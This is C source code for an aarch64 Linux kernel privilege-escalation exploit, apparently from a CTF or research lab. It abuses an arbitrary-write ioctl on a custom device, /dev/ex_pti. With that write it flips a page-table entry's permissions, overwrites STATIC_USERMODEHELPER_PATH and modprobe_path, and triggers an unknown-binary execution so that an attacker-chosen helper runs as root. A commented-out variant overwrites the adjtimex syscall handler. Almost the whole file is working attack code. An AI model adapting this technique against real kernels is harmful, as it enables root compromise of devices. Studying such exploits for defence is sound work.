// aarch64-none-linux-gnu-gcc -O2 -static -I. mte_ctl.c -o mte_ctl
#include <stdio.h>
#include <stdlib.h>
#include <stdbool.h>
#include <stdint.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include "mte_ex_ioctl.h"
#include <sys/timex.h>
#include <syscall.h>
#include "roguard_kernel_layout.h"
__u64 phys_offset;

static int do_ioctl(int fd, unsigned long req, void *arg)
{
    if (ioctl(fd, req, arg) < 0) { perror("ioctl"); return -1; }
    return 0;
}


static int kwrite64(int fd, __u64 kaddr, __u64 val)
{
    struct ex_ioc_data req = {
        .kaddr    = kaddr,
        .len      = 8,
        .user_buf = val,
    };
    return do_ioctl(fd, EX_IOC_AAW, &req);
}

// https://lkmidas.github.io/posts/20210223-linux-kernel-pwn-modprobe/
void get_flag(void){
    puts("[*] Returned to userland, setting up for fake modprobe");
    
    system(ROGUARD_SHARED_UMH_SETUP_CMD);
    system("chmod +x " ROGUARD_SHARED_UMH_PATH);

    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/dummy");
    system("chmod +x /tmp/dummy");

    puts("[*] Run unknown file");
    system("/tmp/dummy");
    system("ls -al /tmp/");

    exit(0);
}

int main(int argc, char **argv)
{
    int fd = open("/dev/ex_pti", O_RDWR);
    if (fd < 0) { perror("open"); return 1; }

    __u64 value = 0;
    __u64 linear_base = ROGUARD_SHARED_LINEAR_BASE;
    phys_offset = ROGUARD_SHARED_PHYS_OFFSET;
    __u64 kpgd_base = linear_base + ROGUARD_SHARED_KPGD_BASE_OFFSET;

    /* AAW 1: modprobe_path overwrite */
    __u64 modprobe_path_static = linear_base + ROGUARD_SHARED_MODPROBE_PATH_STATIC_OFFSET;
    __u64 modprobe_path = linear_base + ROGUARD_SHARED_MODPROBE_PATH_OFFSET;
    __u64 target_pte = 0xffffff807ff79058;
    __u64 target_pte_value = 0x0060000041600701;

    puts("[*] change PTE permission of STATIC_USERMODEHELPER_PATH");
    kwrite64(fd, target_pte, (__u64)&target_pte_value);
    
    puts("[*] wait until TLB cache (maybe?)");
    sleep(5);
    puts("[*] overwrite STATIC_USERMODEHELPER_PATH with \"" ROGUARD_SHARED_UMH_PATH "\"");
    kwrite64(fd, modprobe_path_static, (__u64)ROGUARD_SHARED_UMH_PATH_PADDED);

    puts("[*] overwrite modprobe_path with \"/system/bin/modprobe\"");
    kwrite64(fd, modprobe_path, (__u64)"/hello\x00\x00");

    get_flag();

    // /* AAW 2: syscall overwrite */
    // __u64 __arm64_sys_adjtimex = linear_base + 0x16ffd8;
    // __u64 target_pte = 0xffffff807ff77bf8;
    // __u64 target_pte_value = 0x006000004037f703;
    // puts("[*] change PTE permission of __arm64_sys_adjtimex");
    // kwrite64(fd, target_pte, (__u64)&target_pte_value);

    // puts("[*] wait until TLB cache (maybe?)");
    // sleep(5);

    // struct timex tmx = {0};
    // syscall(SYS_adjtimex, &tmx);
    // puts("before overwrite: syscall adjtimex call");

    // printf("[*] overwrite __arm64_sys_adjtimex (0x%llx) with \"AAAAAAAA\"\n", __arm64_sys_adjtimex);
    // kwrite64(fd, __arm64_sys_adjtimex, (__u64)"AAAAAAAA");

    // puts("after overwrite: syscall adjtimex call");
    // getchar();
    // syscall(SYS_adjtimex, &tmx);

    close(fd);
    return 0;
}
